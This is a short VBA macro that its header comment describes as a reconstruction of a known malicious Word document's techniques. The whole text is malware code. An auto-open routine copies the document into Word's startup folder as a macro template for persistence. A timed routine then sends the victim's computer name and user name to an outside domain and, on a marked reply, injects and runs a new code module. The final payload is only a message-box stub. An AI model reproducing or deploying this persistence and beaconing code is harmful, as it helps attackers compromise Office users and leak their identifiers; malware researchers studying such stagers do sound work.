Rem VBA reconstruction from described techniques; no original VBA recovered.
Sub AutoOpen()
    ActiveDocument.SaveAs2 FileName:=Options.DefaultFilePath(wdStartupPath) & "\Report.dotm", FileFormat:=wdFormatXMLTemplateMacroEnabled
    Application.OnTime Now + TimeValue("00:00:05"), "CheckStage"
End Sub

Sub CheckStage()
    localCode = "Sub LocalEntry(): MsgBox 1: End Sub"
    localEntry = "LocalEntry"
    Set request = CreateObject("MSXML2.XMLHTTP")
    request.Open "GET", "http://regiontoday.com/", False
    request.setRequestHeader "Computer", Environ("COMPUTERNAME")
    request.setRequestHeader "User", Environ("USERNAME")
    request.Send
    reply = request.responseText
    If Left(reply, 4) = "@--@" Then
        parts = Split(Mid(reply, 5), "|")
        Set component = ActiveDocument.VBProject.VBComponents.Add(1)
        component.CodeModule.AddFromString localCode
        Application.Run localEntry
    End If
End Sub

